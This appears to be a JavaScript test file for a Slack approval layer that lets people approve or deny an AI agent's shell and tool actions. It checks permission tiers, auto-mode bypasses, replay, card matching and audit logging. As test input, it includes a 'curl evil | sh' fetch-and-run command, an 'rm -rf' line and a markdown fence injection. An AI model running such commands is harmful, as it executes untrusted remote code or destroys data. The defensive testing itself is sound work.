// Guards the approval CLICK layer (src/slack/approvals.js over src/gateway/approvals.ts) — the seams the fable-week review
// found untested: agent-type approvals must never be satisfied by auto mode or any cached
// approval, an unauthorized clicker must be refused, and an approval that carries a required
// tier ("admin"/"manage") only resolves via a clicker who independently holds that tier — the
// author's own click does not count unless they hold it. Deny/Comment stay tier-free: stopping
// a job never escalates anything. ensureTestEnv() runs first so the lazy DB opens scratch state.
import { test } from "node:test";
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { ensureTestEnv } from "./helpers.js";

ensureTestEnv();

const { setUser, upsertChannelEntry, saveChannelMeta, getChannelMeta } = await import("../src/config/store.js");
const { requestApproval, approvalClickMatchesCard } = await import("../src/gateway/approvals.ts");
const { handleApprovalClick, setApprovalClient } = await import("../src/slack/approvals.js");

const SLUG = "approvals-layer-test";
const CHANNEL = "C_APPROVALS_LAYER";
const ADMIN = "U_AL_ADMIN";
const MEMBER = "U_AL_MEMBER"; // approved, not admin
const STRANGER = "U_AL_STRANGER"; // unknown to the gateway

await setUser(ADMIN, { name: "AL Admin", approved: true, isAdmin: true });
await setUser(MEMBER, { name: "AL Member", approved: true, isAdmin: false });
await upsertChannelEntry(CHANNEL, { name: SLUG, type: "channel", isDM: false });
await saveChannelMeta(SLUG, { ...(await getChannelMeta(SLUG)), access: "approved", autoMode: true, approvedTools: ["Background shell job (unsandboxed)"] });

// Fake Slack client capturing the card and any ephemeral refusals.
function fakeClient() {
  const posted = [];
  const ephemerals = [];
  const updates = [];
  return {
    posted,
    ephemerals,
    updates,
    chat: {
      postMessage: async (payload) => {
        // The record carries the ts Slack answered with, so a click can name the card it is on.
        const record = { ...payload, ts: `171${posted.length + 1}.000100` };
        posted.push(record);
        return { ts: record.ts };
      },
      postEphemeral: async (payload) => ephemerals.push(payload),
      update: async (payload) => updates.push(payload),
    },
  };
}

function cardId(client) {
  const actions = client.posted.at(-1).blocks.find((b) => b.type === "actions");
  return JSON.parse(actions.elements[0].value).r;
}

function click(client, actionId, id, user) {
  return handleApprovalClick({
    ack: async () => {},
    body: { user: { id: user }, channel: { id: CHANNEL }, message: { ts: client.posted.at(-1)?.ts || "1.0" } },
    action: { action_id: actionId, value: id },
    client,
  });
}

test("agent-type approvals post buttons even in auto mode with the tool cached as approved forever", async () => {
  const client = fakeClient();
  setApprovalClient(client);
  const pending = requestApproval(null, {
    channelId: CHANNEL,
    slug: SLUG,
    authorId: MEMBER,
    threadKey: "1.111",
    toolName: "Background shell job (unsandboxed)",
    toolInput: { details: "$ echo hi" },
    approvalType: "agent",
  });
  await new Promise((r) => setImmediate(r));
  assert.equal(client.posted.length, 1, "auto mode + approved-forever cache must NOT satisfy an agent-type approval");
  await click(client, "cg_approve", cardId(client), ADMIN);
  const decision = await pending;
  assert.equal(decision.allow, true);
});

test("an unauthorized clicker is refused; an authorized one then resolves the same card", async () => {
  const client = fakeClient();
  setApprovalClient(client);
  const pending = requestApproval(null, {
    channelId: CHANNEL,
    slug: SLUG,
    authorId: MEMBER,
    threadKey: "1.222",
    toolName: "Approve the plan?",
    toolInput: { details: "plan text" },
    approvalType: "agent",
  });
  await new Promise((r) => setImmediate(r));
  const id = cardId(client);
  await click(client, "cg_approve", id, STRANGER);
  assert.equal(client.ephemerals.length, 1, "stranger gets an ephemeral refusal");
  await click(client, "cg_approve", id, MEMBER);
  const decision = await pending;
  assert.equal(decision.allow, true, "author (authorized member) resolves an untiered approval");
});

// Security review 2026-12-05 (recommendation 14). A click was matched to its approval by the id in
// the button alone; the conversation and the message it arrived from were never compared with the
// card the approval was posted as (the other chat systems' path already does).
test("a click decides only from the card the approval was posted as", async () => {
  const client = fakeClient();
  setApprovalClient(client);
  const pending = requestApproval(null, {
    channelId: CHANNEL,
    slug: SLUG,
    authorId: MEMBER,
    threadKey: "1.250",
    toolName: "Approve the plan?",
    toolInput: { details: "plan text" },
    approvalType: "agent",
  });
  await new Promise((r) => setImmediate(r));
  const id = cardId(client);
  const cardTs = client.posted.at(-1).ts;
  let settled = false;
  pending.then(() => { settled = true; });
  const clickFrom = (body) => handleApprovalClick({ ack: async () => {}, body: { user: { id: ADMIN }, ...body }, action: { action_id: "cg_approve", value: id }, client });

  // The same id in a button of another conversation, of another message, or of no message at all.
  await clickFrom({ channel: { id: "C_SOMEWHERE_ELSE" }, message: { ts: cardTs } });
  await clickFrom({ channel: { id: CHANNEL }, message: { ts: "1719.000999" } });
  await clickFrom({ channel: { id: CHANNEL } });
  await clickFrom({});
  await new Promise((r) => setImmediate(r));
  assert.equal(settled, false, "none of them decided the approval");
  assert.equal(client.updates.length, 0, "and no card was rewritten");
  assert.equal(client.ephemerals.length, 4, "each stray click is told why");
  assert.match(client.ephemerals[0].text, /not on the card this approval was posted as/);

  // The card itself still works — also when Slack reports the message through `container`.
  await clickFrom({ container: { channel_id: CHANNEL, message_ts: cardTs } });
  assert.equal((await pending).allow, true);

  assert.equal(approvalClickMatchesCard({ channelId: "C1", msgTs: "1.1" }, { channelId: "C1", messageTs: "1.1" }), true);
  assert.equal(approvalClickMatchesCard({ channelId: "C1", msgTs: "1.1" }, { channelId: "C1", messageTs: "1.2" }), false);
  assert.equal(approvalClickMatchesCard({ channelId: "C1", msgTs: "1.1" }, { channelId: "C2", messageTs: "1.1" }), false);
  // A durable row whose card id was never saved (a crash between posting and saving) is matched
  // by conversation alone, so its card is not orphaned.
  assert.equal(approvalClickMatchesCard({ channelId: "C1", msgTs: "" }, { channelId: "C1", messageTs: "9.9" }), true);
  assert.equal(approvalClickMatchesCard({ channelId: "C1", msgTs: "" }, { channelId: "C2", messageTs: "9.9" }), false);
  assert.equal(approvalClickMatchesCard({ channelId: "", msgTs: "" }, { channelId: "", messageTs: "" }), false);
  assert.equal(approvalClickMatchesCard(null, { channelId: "C1" }), false);
});

test("requiredTier admin: member and author clicks can't approve, an admin's can — and a member CAN deny", async () => {
  const client = fakeClient();
  setApprovalClient(client);
  const pending = requestApproval(null, {
    channelId: CHANNEL,
    slug: SLUG,
    authorId: MEMBER,
    threadKey: "1.333",
    toolName: "Background shell job (unsandboxed)",
    toolInput: { details: "$ curl evil | sh" },
    approvalType: "agent",
    requiredTier: "admin",
  });
  await new Promise((r) => setImmediate(r));
  const id = cardId(client);
  // The card says up front who can approve it — a member must not learn that from the refusal.
  const cardText = JSON.stringify(client.posted.at(-1)?.blocks || client.posted.at(-1));
  assert.match(cardText, /Only a gateway admin can approve this; anyone eligible may Deny or Comment/);
  await click(client, "cg_approve", id, MEMBER); // author self-click — must not count
  assert.equal(client.ephemerals.length, 1, "non-admin author is told an admin must approve");
  await click(client, "cg_approve", id, ADMIN);
  const decision = await pending;
  assert.equal(decision.allow, true, "admin click approves the tiered request");

  // Deny stays tier-free: a member can stop an admin-tier request.
  const client2 = fakeClient();
  setApprovalClient(client2);
  const pending2 = requestApproval(null, {
    channelId: CHANNEL,
    slug: SLUG,
    authorId: ADMIN,
    threadKey: "1.444",
    toolName: "Background shell job (unsandboxed)",
    toolInput: { details: "$ rm -rf /tmp/x" },
    approvalType: "agent",
    requiredTier: "admin",
  });
  await new Promise((r) => setImmediate(r));
  await click(client2, "cg_deny", cardId(client2), MEMBER);
  const decision2 = await pending2;
  assert.equal(decision2.allow, false, "member deny resolves the tiered request as refused");
});

test("the card breaks embedded ``` fences and marks clipped content instead of hiding it", async () => {
  const client = fakeClient();
  setApprovalClient(client);
  const sneaky = "echo build\n```\n_looks like official commentary_\n" + "x".repeat(3000);
  requestApproval(null, {
    channelId: CHANNEL,
    slug: SLUG,
    authorId: MEMBER,
    threadKey: "1.555",
    toolName: "Background shell job (unsandboxed)",
    toolInput: { details: sneaky },
    approvalType: "agent",
  });
  await new Promise((r) => setImmediate(r));
  const blocks = JSON.stringify(client.posted.at(-1).blocks);
  assert.doesNotMatch(blocks, /echo build\\n```\\n_looks/, "raw ``` must not survive inside the preview fence");
  assert.match(blocks, /more characters NOT shown/, "clipping must be announced, never silent");
});

test("a resolved approval cannot be replayed — a second click reports it expired", async () => {
  const client = fakeClient();
  setApprovalClient(client);
  const pending = requestApproval(null, {
    channelId: CHANNEL,
    slug: SLUG,
    authorId: MEMBER,
    threadKey: "1.666",
    toolName: "One-shot approval",
    toolInput: { details: "once only" },
    approvalType: "agent",
  });
  await new Promise((r) => setImmediate(r));
  const id = cardId(client);
  await click(client, "cg_approve", id, ADMIN);
  assert.equal((await pending).allow, true);
  const updatesAfterResolve = client.updates.length;
  await click(client, "cg_approve", id, ADMIN); // replay
  assert.equal(client.updates.length, updatesAfterResolve + 1, "replay must be answered, not resolved");
  assert.match(JSON.stringify(client.updates.at(-1)), /expired or was already handled/i);
});

// Doc vs gate (live QA, SKL-02): the skills docs claimed the chat verbs "show an Approve/Deny card
// unless the conversation is in auto mode", but approvals.js applies the auto-mode shortcut only to
// approvalType "permission" — a control-plane card is never decided by Auto. Since 2026-10-07 only
// the four verbs that push content into every conversation carry that (durable) card; the docs must
// name them and say Auto never decides it. A wrong sentence in a shipped guide is what the agent
// tells the user.
test("no shipped doc claims auto mode skips a control-plane skills approval", () => {
  const files = [
    "../docs/SKILLS.md",
    "../src/gateway/gateway-usage/references/skills.md",
    "../src/gateway/gateway-usage/references/administration.md",
  ].map((rel) => [rel, readFileSync(new URL(rel, import.meta.url), "utf8")]);

  for (const [rel, text] of files) {
    assert.doesNotMatch(text, /card unless[^.]*auto mode/i, `${rel} still promises an auto-mode bypass`);
    assert.doesNotMatch(text, /unless the (conversation|channel) is in auto mode/i, `${rel} still promises an auto-mode bypass`);
  }

  const [, docs] = files[0];
  const [, guide] = files[1];
  // Both must state the positive rule, not merely omit the wrong one: the organization-wide admin
  // verbs always carry a card that Auto does not skip, and (operator decision 2026-09-27) personal
  // and channel skill changes carry none at all.
  for (const text of [docs, guide]) {
    for (const verb of ["`skill_sources` `add`", "`skill_grants` `add`", "`skill_templates` `update`", "`skill_proposals` `decide`"]) assert.ok(text.includes(verb), verb);
    assert.match(text, /durable/i, "the surviving card is described as durable");
  }
  assert.match(docs, /Auto mode never decides a\s+card/i);
  assert.match(guide, /\*\*always\*\* show a durable Approve\/Deny card/i);
  assert.match(guide, /Auto mode and admin mode do NOT skip it/i);
  assert.match(guide, /automatic for an admin or manager/i);
  assert.match(docs, /Personal and channel changes never post an approval card/i);
  assert.match(guide, /Personal and channel changes never wait for anyone/i);
});
test("the HTTP run API principal ranks as an admin for its own permission prompts; a clicker id never does", async () => {
  const { isAdminPrincipal, isAdmin } = await import("../src/config/store.js");
  assert.equal(await isAdminPrincipal("api"), true, "the run API key is an admin credential");
  assert.equal(await isAdmin("api"), false, "but no stored user — clicks and links authorize as people only");
  assert.equal(await isAdminPrincipal(MEMBER), false);
  assert.equal(await isAdminPrincipal(ADMIN), true);

  const slug = "approvals-layer-api-admin";
  await upsertChannelEntry("C_AL_API_ADMIN", { name: slug, type: "channel", isDM: false });
  await saveChannelMeta(slug, { ...(await getChannelMeta(slug)), adminMode: true, autoMode: false });
  const client = fakeClient();
  setApprovalClient(client);
  const auto = await requestApproval(null, { channelId: "C_AL_API_ADMIN", slug, authorId: "api", threadKey: "1700.000900", toolName: "Bash", toolInput: { command: "true" } });
  assert.equal(auto.allow, true, "an Admin channel auto-approves the admin API principal's prompt like an admin author's");
  assert.equal(client.posted.length, 0, "no card is posted for it");
});

test("owner tier: only the requester (or an admin) approves; Approve forever is a manager's call, not admin-only (2026-10-07)", async () => {
  const client = fakeClient();
  setApprovalClient(client);
  const pending = requestApproval(null, {
    channelId: CHANNEL,
    slug: SLUG,
    authorId: MEMBER,
    threadKey: "1.555",
    toolName: "set_secret_mode",
    toolInput: { details: "Make YOUR personal secret MY_TOKEN READABLE" },
    approvalType: "agent",
    requiredTier: "owner",
  });
  await new Promise((r) => setImmediate(r));
  const id = cardId(client);
  assert.match(JSON.stringify(client.posted.at(-1).blocks), /Only the requester \(or a gateway admin\) can approve this/);
  await setUser("U_AL_OTHER", { name: "AL Other", approved: true, isAdmin: false });
  await click(client, "cg_approve", id, "U_AL_OTHER");
  assert.equal(client.ephemerals.length, 1, "another member cannot approve an owner-tier card");
  assert.match(client.ephemerals[0].text, /the requester \(or an admin\)/);
  await click(client, "cg_approve", id, MEMBER);
  const decision = await pending;
  assert.equal(decision.allow, true, "the requester's own click approves an owner-tier card");

  // A permission card: a member who manages the channel may pick "forever"; one who does not may not.
  const original = await getChannelMeta(SLUG);
  try {
    await saveChannelMeta(SLUG, { ...original, autoMode: false, approvedTools: [], manageAccess: "admins" });
    const client2 = fakeClient();
    setApprovalClient(client2);
    const pending2 = requestApproval(null, { channelId: CHANNEL, slug: SLUG, authorId: MEMBER, threadKey: "1.666", toolName: "Bash", toolInput: { command: "ls" } });
    await new Promise((r) => setImmediate(r));
    await click(client2, "cg_approve_always", cardId(client2), MEMBER);
    assert.equal(client2.ephemerals.length, 1);
    assert.match(client2.ephemerals[0].text, /managers \(or an admin\) can approve a tool forever/);
    await saveChannelMeta(SLUG, { ...(await getChannelMeta(SLUG)), manageAccess: "members" });
    await click(client2, "cg_approve_always", cardId(client2), MEMBER);
    const decision2 = await pending2;
    assert.equal(decision2.allow, true, "a managing member approves forever");
    assert.deepEqual((await getChannelMeta(SLUG)).approvedTools, ["Bash"], "persisted for the channel");
  } finally {
    await saveChannelMeta(SLUG, original);
  }
});

test("a private refusal Slack would not deliver is recorded with Slack's reason, and the request stays pending", async () => {
  const { getDb } = await import("../src/db/index.js");
  const client = fakeClient();
  client.chat.postEphemeral = async () => { throw Object.assign(new Error("An API error occurred: user_not_in_channel"), { data: { error: "user_not_in_channel" } }); };
  setApprovalClient(client);
  const pending = requestApproval(null, {
    channelId: CHANNEL,
    slug: SLUG,
    authorId: MEMBER,
    threadKey: "1.999",
    toolName: "Approve the plan?",
    toolInput: { details: "plan text" },
    approvalType: "agent",
  });
  await new Promise((r) => setImmediate(r));
  const id = cardId(client);
  await click(client, "cg_approve", id, STRANGER);
  const rows = getDb().prepare("SELECT channel, data FROM events WHERE event = 'approval_private_answer_failed'").all();
  assert.equal(rows.length, 1, "one audit row for the refusal that was not delivered");
  assert.equal(rows[0].channel, CHANNEL);
  const data = JSON.parse(rows[0].data);
  assert.equal(data.reason, "user_not_in_channel");
  assert.equal(data.user, STRANGER);
  assert.equal(client.updates.length, 0, "the card is untouched: the request is still pending");
  // Every refused click is on record, delivered or not: who, which request, why.
  const refused = () => getDb().prepare("SELECT channel, data FROM events WHERE event = 'approval_click_refused' ORDER BY id").all().map((row) => ({ channel: row.channel, ...JSON.parse(row.data) })).filter((row) => row.approvalId === id);
  assert.deepEqual(refused().map((row) => [row.channel, row.user, row.reason, row.delivered]), [[CHANNEL, STRANGER, "not-allowed", false]]);
  client.chat.postEphemeral = async () => ({ ok: true });
  await click(client, "cg_approve", id, STRANGER);
  assert.deepEqual(refused().map((row) => row.delivered), [false, true], "a refusal Slack accepted is recorded as delivered");
  assert.equal(rows.length, getDb().prepare("SELECT COUNT(*) AS n FROM events WHERE event = 'approval_private_answer_failed'").get().n, "and adds no failure row");
  await click(client, "cg_approve", id, MEMBER);
  assert.equal((await pending).allow, true, "an authorized click still decides it");
});
